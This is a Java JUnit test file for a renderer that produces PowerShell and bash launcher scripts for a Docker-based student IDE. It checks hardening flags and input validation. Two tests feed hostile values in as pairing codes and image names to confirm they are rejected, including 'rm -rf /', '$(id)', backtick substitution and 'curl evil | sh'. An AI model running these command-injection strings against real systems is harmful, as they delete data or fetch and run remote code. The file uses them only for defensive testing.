package ar.edu.utn.frc.tup.p4.assessment.session.web;

import ar.edu.utn.frc.tup.p4.assessment.session.web.LaunchScriptRenderer.Shell;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.EnumSource;
import org.junit.jupiter.params.provider.NullAndEmptySource;
import org.junit.jupiter.params.provider.ValueSource;

import java.util.ArrayList;
import java.util.List;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

import static org.assertj.core.api.Assertions.assertThat;

/**
 * The rendered launch scripts. The golden argument vectors below are copied by hand from the desktop
 * repository's run command contract ({@code docs/run-command-contract.md}, built by
 * {@code buildRunCommand} / {@code runCommandArgs} in {@code packages/core/src/run-command.ts}), which is
 * the SOURCE OF TRUTH of the {@code docker run}: when the contract changes, these vectors must change with
 * it, and a drifting script fails here instead of reaching a student.
 */
class LaunchScriptRendererTest {

    private static final String CODE = "7KQX-M2XP";
    private static final String IMAGE =
            "registro.example.invalid/aulaquest/tpi-desktop@sha256:7c73e7304a117d6d3a2419d559f293929866a8c8d5d9d76887e02410aabad8a5";
    private static final String OTHER_CODE = "ABCD-EFGH";
    private static final String OTHER_IMAGE =
            "registry.local:5000/team/app@sha256:fedcba9876543210fedcba9876543210fedcba9876543210fedcba9876543210";
    private static final Pattern EXIT_TOKEN = Pattern.compile("(?i)\\bexit\\b");
    private static final Pattern SINGLE_QUOTED = Pattern.compile("'((?:[^']|'')*)'");

    /** The PowerShell contract of the desktop repo, flag by flag, for {@link #CODE} and {@link #IMAGE}. */
    private static final List<String> WINDOWS_GOLDEN = List.of(
            "run", "--rm", "--name", "tpi-desktop",
            "--cap-drop=ALL", "--cap-add=SETUID", "--cap-add=SETGID",
            "--security-opt=no-new-privileges",
            "--security-opt=seccomp=unconfined",
            "--read-only",
            "--tmpfs=/tmp:rw,nosuid,nodev,size=256m",
            "--tmpfs=/home/tpi:rw,nosuid,nodev,noexec,size=64m,uid=1000,gid=1000,mode=0700",
            "--shm-size=64m",
            "--memory-reservation=512m", "--memory=2g", "--memory-swap=2g", "--pids-limit=1024",
            "--stop-timeout=20",
            "-e", "DISPLAY=:0", "-e", "WAYLAND_DISPLAY=wayland-0", "-e", "XDG_RUNTIME_DIR=/mnt/wslg/runtime-dir",
            "-v", "/run/desktop/mnt/host/wslg/.X11-unix:/tmp/.X11-unix", "-v", "/run/desktop/mnt/host/wslg:/mnt/wslg",
            "-v", "/var/run/docker.sock:/var/run/docker.sock",
            "-v", "tpi-desktop-data:/data",
            "-e", "TPI_PAIRING_CODE=" + CODE,
            IMAGE);

    /**
     * The Linux X11 branch: same hardening, volume and environment, X11 instead of WSLg.
     *
     * <p>This vector is SELF-REFERENTIAL: the desktop repository's run command contract defines only the
     * WSLg / Windows command, so there is nothing upstream to compare the Linux flags with and native Linux
     * is still unverified there. Revisit it (and the renderer) when the desktop repo defines a Linux
     * contract.
     */
    private static final List<String> LINUX_GOLDEN = List.of(
            "run", "--rm", "--name", "tpi-desktop",
            "--cap-drop=ALL", "--cap-add=SETUID", "--cap-add=SETGID",
            "--security-opt=no-new-privileges",
            "--security-opt=seccomp=unconfined",
            "--read-only",
            "--tmpfs=/tmp:rw,nosuid,nodev,size=256m",
            "--tmpfs=/home/tpi:rw,nosuid,nodev,noexec,size=64m,uid=1000,gid=1000,mode=0700",
            "--shm-size=64m",
            "--memory-reservation=512m", "--memory=2g", "--memory-swap=2g", "--pids-limit=1024",
            "--stop-timeout=20",
            "-e", "DISPLAY",
            "-v", "/tmp/.X11-unix:/tmp/.X11-unix",
            "--add-host=host.docker.internal:host-gateway",
            "-v", "/var/run/docker.sock:/var/run/docker.sock",
            "-v", "tpi-desktop-data:/data",
            "-e", "TPI_PAIRING_CODE=" + CODE,
            IMAGE);

    private static List<String> quotedTokens(String text) {
        List<String> tokens = new ArrayList<>();
        Matcher matcher = SINGLE_QUOTED.matcher(text);
        while (matcher.find()) {
            tokens.add(matcher.group(1));
        }
        return tokens;
    }

    /** The argument list of the bash launcher: the "set --" block, before the image is read from it. */
    private static String linuxArgsBlock(String script) {
        return between(script, "    set -- \\\n", "\n    image=");
    }

    private static String between(String script, String start, String end) {
        int from = script.indexOf(start) + start.length();
        return script.substring(from, script.indexOf(end, from));
    }

    @Test
    void thePowerShellScriptRunsExactlyTheDesktopContractArguments() {
        String script = LaunchScripts.render(Shell.POWERSHELL, CODE, IMAGE);

        assertThat(LaunchScriptRenderer.windowsRunArgs(CODE, IMAGE)).containsExactlyElementsOf(WINDOWS_GOLDEN);
        String argsBlock = between(script, "$runArgs = @(\n", "\n    )");
        assertThat(quotedTokens(argsBlock)).containsExactlyElementsOf(WINDOWS_GOLDEN);
        WINDOWS_GOLDEN.forEach(token -> assertThat(script).contains(token));
        // Only the way the docker client starts changes: a hidden, detached process, never `docker run -d`.
        assertThat(script).contains("Start-Process -FilePath $dockerCommand -ArgumentList ($runArgs -join ' ')"
                + " -WindowStyle Hidden -PassThru -RedirectStandardOutput $outFile -RedirectStandardError $errFile"
                + " -ErrorAction Stop");
        assertThat(script).contains("(Get-Date).AddMilliseconds(" + LaunchScriptRenderer.LAUNCH_WAIT_SECONDS * 1000 + ")");
        assertThat(script).doesNotContain("& docker @runArgs").doesNotContain("'-d'").doesNotContain("run -d");
        assertThat(WINDOWS_GOLDEN).doesNotContain("-d", "--detach");
    }

    @Test
    void theLinuxBranchRunsTheHardenedCommandOnX11() {
        String script = LaunchScripts.render(Shell.POSIX, CODE, IMAGE);

        assertThat(LaunchScriptRenderer.linuxRunArgs(CODE, IMAGE)).containsExactlyElementsOf(LINUX_GOLDEN);
        assertThat(quotedTokens(linuxArgsBlock(script))).containsExactlyElementsOf(LINUX_GOLDEN);
        assertThat(script).contains("nohup docker \"$@\"", "nohup setsid docker \"$@\"");
        assertThat(script).contains("limit=$(( " + LaunchScriptRenderer.LAUNCH_WAIT_SECONDS + " * 4 ))");
        assertThat(LINUX_GOLDEN).doesNotContain("-d", "--detach");
        assertThat(script).doesNotContain("WAYLAND_DISPLAY").doesNotContain("XDG_RUNTIME_DIR")
                .doesNotContain("wslg");
    }

    @Test
    void theLinuxBranchSharesEveryHardeningFlagWithTheWindowsOne() {
        List<String> shared = WINDOWS_GOLDEN.subList(WINDOWS_GOLDEN.indexOf("--cap-drop=ALL"),
                WINDOWS_GOLDEN.indexOf("--stop-timeout=20") + 1);

        assertThat(LINUX_GOLDEN).containsSubsequence(shared);
        assertThat(LINUX_GOLDEN).containsSubsequence("-v", "tpi-desktop-data:/data");
    }

    @Test
    void theDesktopContainerHasNoSwapBeyondItsMemory() {
        List<String> args = LaunchScriptRenderer.windowsRunArgs(CODE, IMAGE);
        String memory = args.stream().filter(arg -> arg.startsWith("--memory=")).findFirst().orElseThrow();
        String swap = args.stream().filter(arg -> arg.startsWith("--memory-swap=")).findFirst().orElseThrow();

        assertThat(swap).as("no swap beyond the memory of the container").isEqualTo("--memory-swap="
                + memory.substring("--memory=".length()));
        assertThat(memory).isEqualTo("--memory=2g");
        assertThat(args).as("a guarantee below the high safety cap").contains("--memory-reservation=512m")
                .doesNotContain("--memory=1536m", "--memory-swap=1536m");
    }

    @Test
    void theLinuxLauncherHasNoMacBranch() {
        String script = LaunchScripts.render(Shell.POSIX, CODE, IMAGE);

        // A Mac uses the app that needs no Docker (install-vm.sh): on macOS the installer stops with APP-E01.
        assertThat(script).doesNotContain("Darwin", "XQuartz", "xdpyinfo", "--platform=linux/amd64",
                "host.docker.internal:0");
    }

    @Test
    void theLinuxLauncherNeedsADisplayAndTheX11SocketAndNeverReadsStdin() {
        String script = LaunchScripts.render(Shell.POSIX, CODE, IMAGE);

        assertThat(script).contains("if [ -n \"${DISPLAY:-}\" ] && [ -d /tmp/.X11-unix ]; then");
        assertThat(script).contains("xhost +SI:localuser:$(id -un)", "xhost -SI:localuser:$(id -un)",
                "user id 1000");
        // xhost is not on every desktop: the fix names the package that brings it before using it.
        assertThat(script).contains("sudo apt install x11-xserver-utils", "sudo pacman -S xorg-xhost",
                "sudo dnf install xhost");
        assertThat(script).doesNotContain("xhost +local:");
        // The only read takes the lines of a here-string, never the script that bash is reading from stdin.
        assertThat(script.split("\\bread -r\\b", -1)).hasSize(2);
        assertThat(script).contains("done <<< \"${error_fixes[$i]}\"");
        assertThat(script).contains("docker pull \"$IMAGE\" >\"$pull_log\" 2>&1 </dev/null &");
        assertThat(script).contains("docker image inspect \"$image\" >/dev/null 2>&1 </dev/null");
        assertThat(script).contains("nohup docker \"$@\" </dev/null >\"${log:-/dev/null}\" 2>&1 &");
    }

    @Test
    void theBashLauncherRunsNothingUntilItIsFullyDownloaded() {
        String script = LaunchScripts.render(Shell.POSIX, CODE, IMAGE);

        assertThat(script).startsWith("#!/usr/bin/env bash\n");
        assertThat(script).endsWith("\nmain \"$@\"\n");
        assertThat(script.lines().filter(line -> line.equals("main \"$@\"")).count()).isEqualTo(1);
    }

    @Test
    void bothScriptsLookForTheInstalledImageBeforeInstallingAndCheckTheNameBeforeRunning() {
        String ps = LaunchScripts.render(Shell.POWERSHELL, CODE, IMAGE);
        assertThat(ps.indexOf("$dockerCommand = Find-DockerClient")).isPositive()
                .isLessThan(ps.indexOf("& $dockerCommand info --format"));
        assertThat(ps.indexOf("& $dockerCommand info --format"))
                .isLessThan(ps.indexOf("& $dockerCommand image inspect $image"));
        assertThat(ps.indexOf("& $dockerCommand image inspect $image"))
                .isLessThan(ps.indexOf("$null = Install-Ide"));
        // The last check of the name is the one before the memory step, after a possible install.
        assertThat(ps.indexOf("$null = Install-Ide")).isLessThan(ps.lastIndexOf("& $dockerCommand ps -a"));
        assertThat(ps.lastIndexOf("& $dockerCommand ps -a"))
                .isLessThan(ps.indexOf("Start-Process -FilePath $dockerCommand -ArgumentList"));
        assertThat(ps).contains("docker stop tpi-desktop", "wsl --update", "wsl --shutdown", "APP-E04", "APP-E14");
        assertThat(ps).contains("Docker Desktop.exe", "resources\\bin\\docker.exe",
                "Programs\\DockerDesktop", "desktop start --timeout 180").doesNotContain("winget");
        // The installer looks for docker on the PATH: a client found in the Docker Desktop folders is added to it.
        assertThat(ps).contains("$env:PATH = (Split-Path -Parent $dockerCommand)");

        String sh = LaunchScripts.render(Shell.POSIX, CODE, IMAGE);
        int launch = sh.indexOf("print_banner 'AulaQuest - Practical IDE launcher'");
        assertThat(launch).isPositive();
        assertThat(sh.indexOf("docker image inspect \"$image\"")).isGreaterThan(launch)
                .isLessThan(sh.indexOf("if ! install_ide; then"));
        int nameCheck = sh.indexOf("docker ps -a", sh.indexOf("if ! install_ide; then"));
        assertThat(nameCheck).isPositive().isLessThan(sh.indexOf("nohup setsid docker \"$@\""));
        assertThat(sh).contains("docker stop tpi-desktop", "APP-E14");
    }

    @Test
    void thePowerShellLauncherChecksForAnOpenIdeBeforeInstalling() {
        String ps = LaunchScripts.render(Shell.POWERSHELL, CODE, IMAGE);
        int install = ps.indexOf("$null = Install-Ide");

        assertThat(ps.indexOf("& $dockerCommand ps -a")).as("the open IDE is reported before the installer runs")
                .isPositive().isLessThan(install);
        assertThat(ps.indexOf("Restore-WslOriginal $launchId $false $true")).isLessThan(install);
        assertThat(ps).doesNotContain("StartsWith('s')", "StartsWith('y')");
    }

    @Test
    void anInstalledImageSkipsTheInstallerAndAMissingOneRunsItWithItsOwnStepCount() {
        String ps = LaunchScripts.render(Shell.POWERSHELL, CODE, IMAGE);
        String sh = LaunchScripts.render(Shell.POSIX, CODE, IMAGE);

        assertThat(ps).contains("$installStep.Total = 7", "$installStep.Total = 2");
        assertThat(sh).contains("step_total=6", "step_total=2");
        assertThat(ps).contains("The IDE is not installed on this computer yet");
        assertThat(sh).contains("The IDE is not installed on this computer yet");
    }

    @ParameterizedTest
    @EnumSource(Shell.class)
    void thePullMessageWarnsThatTheCodeExpiresAfterFiveMinutes(Shell shell) {
        assertThat(LaunchScripts.render(shell, CODE, IMAGE)).contains(
                "The pairing code expires 5 minutes after it was requested: if it expires during the download, "
                        + "request a new one on the web page.");
    }

    @ParameterizedTest
    @EnumSource(Shell.class)
    void theScriptsTellTheStudentTheAppKeepsStartingAndWhatToDoIfNoWindowAppears(Shell shell) {
        String script = LaunchScripts.render(shell, CODE, IMAGE);

        assertThat(script).contains("The IDE is starting. You can close this window.",
                "To close the IDE from a terminal, run: docker stop tpi-desktop",
                "If no IDE window appears within about a minute, close it that way and run this command again.",
                "If the pairing code expired or was already used, request a new one on the web page.");
        assertThat(LaunchScriptRenderer.LAUNCH_WAIT_SECONDS).isEqualTo(25);
    }

    @Test
    void thePosixScriptRemovesItsLogWhenItEndsOrIsInterrupted() {
        String script = LaunchScripts.render(Shell.POSIX, CODE, IMAGE);

        assertThat(script).contains("trap '[ -z \"$log\" ] || rm -f \"$log\"' EXIT HUP INT TERM");
        assertThat(script.indexOf("log=$(mktemp")).isLessThan(script.indexOf("trap '[ -z \"$log\" ]"));
    }

    @Test
    void thePowerShellScriptUsesOneFixedFolderAndFixedFileNames() {
        String script = LaunchScripts.render(Shell.POWERSHELL, CODE, IMAGE);

        assertThat(script).contains("'tpi-desktop-launch'", "'launch.out'", "'launch.err'");
        assertThat(script).doesNotContain("\"tpi-desktop-$suffix");
    }

    @ParameterizedTest
    @EnumSource(Shell.class)
    void aLocalImageIdIsNotPulled(Shell shell) {
        String localImage = "sha256:7c73e7304a117d6d3a2419d559f293929866a8c8d5d9d76887e02410aabad8a5";

        String script = LaunchScripts.render(shell, CODE, localImage);

        assertThat(script).contains(localImage);
        assertThat(script).contains(shell == Shell.POWERSHELL ? "$image.Contains('@')" : "*@*)");
    }

    @ParameterizedTest
    @EnumSource(Shell.class)
    void hostileCodesRenderOnlyTheInvalidCodeScript(Shell shell) {
        List<String> hostile = new ArrayList<>(List.of(
                "ABCD-EFGH'; rm -rf /; '",
                "ABCD-EFGH\"; calc; \"",
                "ABCD-EFGH`id`",
                "ABCD-EFGH$(id)",
                "${IFS}ABCD-EFGH",
                "ABCD-EFGH\n; curl evil | sh",
                "ABCD-EFGH\r\nWrite-Host pwned",
                "ABCD-EFGH;calc",
                "ABCD-EFGH&calc",
                "ABCD-EFGH|calc",
                "ABCD-EFGH<x>y",
                "ABCD-EFGH0",
                "ABCD-EFGHJ",
                "ABC",
                "ABCD-EFG1",
                "ＡＢＣＤ-ＥＦＧＨ",
                " ",
                ";"));
        hostile.add(null);
        hostile.add("");

        for (String code : hostile) {
            String script = LaunchScripts.render(shell, code, IMAGE);

            assertThat(script).as("code %s", code).isEqualTo(LaunchScripts.invalidCode(shell));
            assertThat(script).doesNotContain("docker run").doesNotContain("TPI_PAIRING_CODE");
        }
    }

    @ParameterizedTest
    @EnumSource(Shell.class)
    void anInvalidCodeScriptSaysWhatToDo(Shell shell) {
        assertThat(LaunchScripts.invalidCode(shell)).contains("[X] APP-E20  The pairing code is not valid or has "
                + "expired", "Go back to the web page, request a new code and run the new command.");
    }

    @ParameterizedTest
    @EnumSource(Shell.class)
    void aLooselyTypedCodeIsPrintedInItsCanonicalForm(Shell shell) {
        String canonical = LaunchScripts.render(shell, "7KQX-M2XP", IMAGE);

        assertThat(LaunchScripts.render(shell, "7kqx m2xp", IMAGE)).isEqualTo(canonical);
        assertThat(LaunchScripts.render(shell, "7KQXM2XP", IMAGE)).isEqualTo(canonical);
        assertThat(canonical).contains("TPI_PAIRING_CODE=7KQX-M2XP");
    }

    @ParameterizedTest
    @NullAndEmptySource
    @ValueSource(strings = {
        "ghcr.io/team/app:1.0.0",
        "ghcr.io/team/app",
        "GHCR.io/team/app@sha256:7c73e7304a117d6d3a2419d559f293929866a8c8d5d9d76887e02410aabad8a5",
        "ghcr.io/team/app@sha256:abc",
        "ghcr.io/team/app@sha256:7c73e7304a117d6d3a2419d559f293929866a8c8d5d9d76887e02410aabad8a5'; calc; '",
        "ghcr.io/team/app@sha256:7c73e7304a117d6d3a2419d559f293929866a8c8d5d9d76887e02410aabad8a5\nrm -rf",
        "$(id)@sha256:7c73e7304a117d6d3a2419d559f293929866a8c8d5d9d76887e02410aabad8a5",
    })
    void anUnusableImageRendersTheNotConfiguredMessageNeverACommand(String image) {
        for (Shell shell : Shell.values()) {
            String script = LaunchScripts.render(shell, CODE, image);

            assertThat(script).contains(LaunchScriptRenderer.IMAGE_NOT_CONFIGURED);
            assertThat(script).doesNotContain("docker run").doesNotContain("TPI_PAIRING_CODE")
                    .doesNotContain(CODE);
        }
    }

    @Test
    void thePowerShellScriptsNeverUseExit() {
        List<String> scripts = List.of(
                LaunchScripts.render(Shell.POWERSHELL, CODE, IMAGE),
                LaunchScripts.render(Shell.POWERSHELL, "bad", IMAGE),
                LaunchScripts.render(Shell.POWERSHELL, CODE, null),
                LaunchScripts.invalidCode(Shell.POWERSHELL));

        scripts.forEach(script -> {
            assertThat(EXIT_TOKEN.matcher(script).find()).as(script).isFalse();
            assertThat(script).doesNotContain("Stop-Process").doesNotContain("[Environment]::Exit");
            assertThat(script).contains("& {");
        });
        assertThat(scripts.get(0)).startsWith("# AulaQuest practical IDE launcher").contains("return");
    }

    @Test
    void onlyTheCodeAndTheImageAreEverInterpolated() {
        for (Shell shell : Shell.values()) {
            String first = LaunchScripts.render(shell, CODE, IMAGE);
            String second = LaunchScripts.render(shell, OTHER_CODE, OTHER_IMAGE);

            // The code once, in the docker run; the image there and in the installer core.
            assertThat(first.split(Pattern.quote(CODE), -1)).as("code occurrences").hasSize(2);
            assertThat(first.split(Pattern.quote(IMAGE), -1)).as("image occurrences").hasSize(3);
            assertThat(first.replace(CODE, "<code>").replace(IMAGE, "<image>"))
                    .isEqualTo(second.replace(OTHER_CODE, "<code>").replace(OTHER_IMAGE, "<image>"));
        }
    }

    @Test
    void renderingIsDeterministic() {
        for (Shell shell : Shell.values()) {
            assertThat(LaunchScripts.render(shell, CODE, IMAGE))
                    .isEqualTo(LaunchScripts.render(shell, CODE, IMAGE));
        }
    }

    @ParameterizedTest
    @EnumSource(Shell.class)
    void scriptsAreAsciiWithLineFeedsOnly(Shell shell) {
        for (String script : List.of(LaunchScripts.render(shell, CODE, IMAGE),
                LaunchScripts.invalidCode(shell),
                LaunchScripts.render(shell, CODE, null))) {
            assertThat(script).doesNotContain("\r").endsWith("\n");
            assertThat(script.chars().allMatch(c -> c < 128)).isTrue();
        }
    }

    @Test
    void eachLanguageRendersItsOwnMessagesAroundTheSameCommand() {
        for (Shell shell : Shell.values()) {
            String english = LaunchScripts.render(shell, CODE, IMAGE);
            String spanish = LaunchScriptRenderer.render(shell, CODE, IMAGE, InstallLanguage.ES,
                    LaunchScripts.REQUIREMENTS);
            String portuguese = LaunchScriptRenderer.render(shell, CODE, IMAGE, InstallLanguage.PT,
                    LaunchScripts.REQUIREMENTS);

            assertThat(english).contains("AulaQuest - Practical IDE launcher");
            assertThat(spanish).contains("AulaQuest - Lanzador del IDE de pr\u00e1cticos",
                    "Tu c\u00f3digo de vinculaci\u00f3n no se us\u00f3.");
            assertThat(portuguese).contains("AulaQuest - Inicializador da IDE de pr\u00e1ticas");
            assertThat(spanish).contains("TPI_PAIRING_CODE=" + CODE, IMAGE);
            assertThat(LaunchScriptRenderer.invalidCode(shell, InstallLanguage.ES)).contains("APP-E20",
                    "venci\u00f3");
        }
    }

    @Test
    void thePowerShellScriptAppliesTheWslStandardBeforeLookingForDocker() {
        String ps = LaunchScripts.render(Shell.POWERSHELL, CODE, IMAGE);

        // The client is only looked up first (PATH and folders, no call to Docker): the recovery and the watcher
        // need it. The file is written before the first call to Docker.
        int write = ps.indexOf("[System.IO.File]::Replace($wslTemp, $wslPath");
        assertThat(ps.indexOf("$env:TPI_WSLCONFIG_PATH")).isPositive().isLessThan(write);
        assertThat(write).as("the standard is written before Docker is called")
                .isLessThan(ps.indexOf("$memRaw = & $dockerCommand info"));
        assertThat(ps).contains("function Set-WslStandard", "function Get-WslCeilingMb",
                "@('wsl2', 'memory', ([string]$wslCeilingMb + 'MB'))", "TPI_TEST_TOTAL_RAM_BYTES",
                "Win32_ComputerSystem", "TotalPhysicalMemory",
                "@('wsl2', 'swap', '2GB')", "@('experimental', 'autoMemoryReclaim', 'dropCache')",
                "$env:TPI_SKIP_WSLCONFIG -ne '1'", ".tpi-original", ".tpi-state", ".tpi-tmp",
                "# Managed by TPI Assessment", "System.Text.UTF8Encoding($false)");
        // The old values of the previous script, its 8 GiB floor and the sparse VHD are gone.
        assertThat(ps).doesNotContain("@('wsl2', 'memory', '8GB')", "@('wsl2', 'swap', '4GB')",
                "@('experimental', 'autoMemoryReclaim', 'gradual')", "7730941133", "sparseVhd",
                "@('wsl2', 'memory', '5GB')");
        assertThat(LaunchScripts.render(Shell.POSIX, CODE, IMAGE)).doesNotContain("wslconfig");
    }

    @Test
    void thePowerShellScriptStartsAHiddenWatcherThatRestoresTheFile() {
        String ps = LaunchScripts.render(Shell.POWERSHELL, CODE, IMAGE);

        assertThat(ps).contains("param($clientPid, $launchId, $wslPath, $dockerClient)", "wsl-restore-", "'.ps1'",
                "'.started'", "Wait-Process -Id $clientPid", "-ArgumentList @('-NoProfile'", "'-NonInteractive'",
                "'-ExecutionPolicy'", "'Bypass'", "'tpi-desktop-launch'", "('\"' + $dockerCommand + '\"'))")
                .doesNotContain("Stop-Process");
        // The watcher and the restore ask the client the launcher resolved, never a bare docker on the PATH.
        assertThat(between(ps, "$restoreText = @'", "\n'@")).contains("& (Get-DockerClientCommand) ps -a")
                .doesNotContain("& docker ps");
        // A stale marker at the same path must be gone before the watcher starts.
        assertThat(ps.indexOf("Remove-Item -LiteralPath $startedFile"))
                .isPositive()
                .isLessThan(ps.indexOf("Start-Process -FilePath (Get-Process -Id $PID).Path"));
        assertThat(EXIT_TOKEN.matcher(ps).find()).as("the watcher text avoids the token too").isFalse();
    }

    @Test
    void thePowerShellScriptRestartsWslOnlyAfterAskingAndBeforeUsingTheCode() {
        String ps = LaunchScripts.render(Shell.POWERSHELL, CODE, IMAGE);
        int ask = ps.indexOf("Read-Host");
        int shutdown = ps.indexOf("& $wslCommand.Source --shutdown");
        int start = ps.indexOf("Start-Process -FilePath $dockerCommand");

        assertThat(ask).isPositive().isLessThan(shutdown);
        assertThat(shutdown).isLessThan(start);
        assertThat(ps).contains("desktop stop --timeout 120", "desktop start --timeout 180",
                "--list --running --quiet", "TPI_RESTART_ANSWER", "TPI_DAEMON_WAIT_SECONDS",
                "WSL_UTF8", "* 0.93", "2147483648", "$yes -notcontains $answerText").doesNotContain("Stop-Process", "4992899481", "5368709120");
    }

    @Test
    void thePowerShellScriptGivesTheVmCacheBackAfterThePullAndFromTheWatcher() {
        String ps = LaunchScripts.render(Shell.POWERSHELL, CODE, IMAGE);
        int pull = ps.indexOf("$null = Install-Ide");
        int start = ps.indexOf("Start-Process -FilePath $dockerCommand");

        assertThat(ps).contains("function Invoke-WslReclaim() {",
                "-d docker-desktop --exec sh -c",
                "$vmScript = 'sync; echo 1 > /proc/sys/vm/drop_caches; echo 1 > /proc/sys/vm/compact_memory'",
                "TPI_RECLAIM_SECONDS", "$reclaimSeconds = 60", "Wait-Process -Id $clientPid -Timeout $reclaimSeconds",
                "{ Invoke-WslReclaim }");
        // The reclaim always runs: no threshold on the cache.
        assertThat(ps).doesNotContain("grep ^Cached", "$minCachedKb", "-gt 1048576", "-gt 2097152");
        // The one-shot reclaim runs between the install (and its download) and the start of the app.
        int once = ps.indexOf("        Invoke-WslReclaim\n", pull);
        assertThat(once).isGreaterThan(pull).isLessThan(start);
        // The watcher gets the function in its own text, so its loop can call it.
        assertThat(ps.indexOf("function Invoke-WslReclaim")).isLessThan(ps.indexOf("$watchTail = @'"));
        // One last reclaim when the app is gone, after the restore and only while Docker answers.
        int restore = ps.indexOf("Restore-WslOriginal $launchId $false", ps.indexOf("$watchTail = @'"));
        assertThat(ps.indexOf("if ($daemonUp) { Invoke-WslReclaim }", restore)).isGreaterThan(restore);
    }

    @Test
    void theRestartTextsSayTheLaunchGoesOnAndOnlyATooSmallVmStops() {
        String ps = LaunchScripts.render(Shell.POWERSHELL, CODE, IMAGE);

        assertThat(ps).contains("The IDE starts anyway with the memory WSL has now.",
                "If you say no, the IDE opens anyway.",
                "APP-E19", "and the IDE needs at least 2 GiB.")
                .doesNotContain("cannot get the course standard of memory", "The course standard is 5 GB",
                        "\"memory=5GB\"");
        assertThat(LaunchScripts.renderOpen(Shell.POWERSHELL, IMAGE))
                .contains("APP-E19").doesNotContain("pairing code");
    }

    /** The golden vector without its code variable: the only difference of the open launcher. */
    private static List<String> withoutCode(List<String> golden) {
        List<String> tokens = new ArrayList<>(golden);
        int at = tokens.indexOf("TPI_PAIRING_CODE=" + CODE);
        assertThat(tokens.get(at - 1)).isEqualTo("-e");
        tokens.subList(at - 1, at + 1).clear();
        return tokens;
    }

    @Test
    void theOpenWindowsScriptRunsThePairingVectorWithoutTheCodeVariable() {
        String script = LaunchScripts.renderOpen(Shell.POWERSHELL, IMAGE);

        assertThat(LaunchScriptRenderer.windowsRunArgs(null, IMAGE))
                .containsExactlyElementsOf(withoutCode(WINDOWS_GOLDEN));
        assertThat(quotedTokens(between(script, "$runArgs = @(\n", "\n    )")))
                .containsExactlyElementsOf(withoutCode(WINDOWS_GOLDEN));
        assertThat(script).contains("Start-Process -FilePath $dockerCommand -ArgumentList");
    }

    @Test
    void theOpenLinuxScriptRunsThePairingVectorWithoutTheCodeVariable() {
        String script = LaunchScripts.renderOpen(Shell.POSIX, IMAGE);

        assertThat(LaunchScriptRenderer.linuxRunArgs(null, IMAGE))
                .containsExactlyElementsOf(withoutCode(LINUX_GOLDEN));
        assertThat(quotedTokens(linuxArgsBlock(script)))
                .containsExactlyElementsOf(withoutCode(LINUX_GOLDEN));
        assertThat(script).contains("nohup docker \"$@\"", "nohup setsid docker \"$@\"");
    }

    @ParameterizedTest
    @EnumSource(Shell.class)
    void theOpenScriptsNeverMentionACodeOrAskForANewOne(Shell shell) {
        String script = LaunchScripts.renderOpen(shell, IMAGE);

        assertThat(script).doesNotContain(CODE, "TPI_PAIRING_CODE", "pairing code", "request a new",
                "expires", "Your pairing code was not used.");
        assertThat(script).contains("docker stop tpi-desktop");
    }

    @ParameterizedTest
    @EnumSource(Shell.class)
    void theOpenScriptsInterpolateOnlyTheImage(Shell shell) {
        assertThat(LaunchScripts.renderOpen(shell, IMAGE).replace(IMAGE, "<image>"))
                .isEqualTo(LaunchScripts.renderOpen(shell, OTHER_IMAGE).replace(OTHER_IMAGE, "<image>"));
        assertThat(LaunchScripts.renderOpen(shell, IMAGE)).contains(IMAGE);
    }

    @ParameterizedTest
    @EnumSource(Shell.class)
    void theOpenScriptsWithoutAUsableImageRenderTheNotConfiguredMessage(Shell shell) {
        for (String image : new String[] {null, "", "registry.example/app:latest"}) {
            assertThat(LaunchScripts.renderOpen(shell, image))
                    .isEqualTo(LaunchScripts.imageNotConfigured(shell));
        }
    }

    @ParameterizedTest
    @EnumSource(Shell.class)
    void theOpenScriptsAreDeterministicAsciiWithLineFeedsOnly(Shell shell) {
        String script = LaunchScripts.renderOpen(shell, IMAGE);

        assertThat(script).isEqualTo(LaunchScripts.renderOpen(shell, IMAGE));
        assertThat(script).doesNotContain("\r").endsWith("\n");
        assertThat(script.chars().allMatch(c -> c < 128)).isTrue();
    }
}
